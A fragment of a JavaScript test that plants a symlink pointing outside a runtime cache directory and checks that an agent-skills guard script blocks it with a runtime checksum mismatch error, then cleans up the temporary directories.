      const eq = equip(dir, { noBackup: true, env })
      symPath = join(eq.runtimeCache.cacheDir, 'symlink-trap')
      symlinkSync(outside, symPath, process.platform === 'win32' ? 'junction' : 'dir')
      const res = spawnSync(process.execPath, [join(dir, '.agents/skills/pf-run.mjs'), 'guard', '--stage', 'stop-check', '--dir', dir], {
        cwd: dir, env, encoding: 'utf8', windowsHide: true,
      })
      if (res.status !== EXIT.FACT || !res.stderr.includes('BLOCKED_RUNTIME_SHA_MISMATCH')) {
        return `运行时内符号链接未被拦截：status=${res.status} err=${res.stderr}`
      }
      return true
    } finally {
      removeSymlinkSafe(symPath)
      rmTree(outside)
      rmTree(dir)
      rmTree(fakeHome)
    }
  }])
}
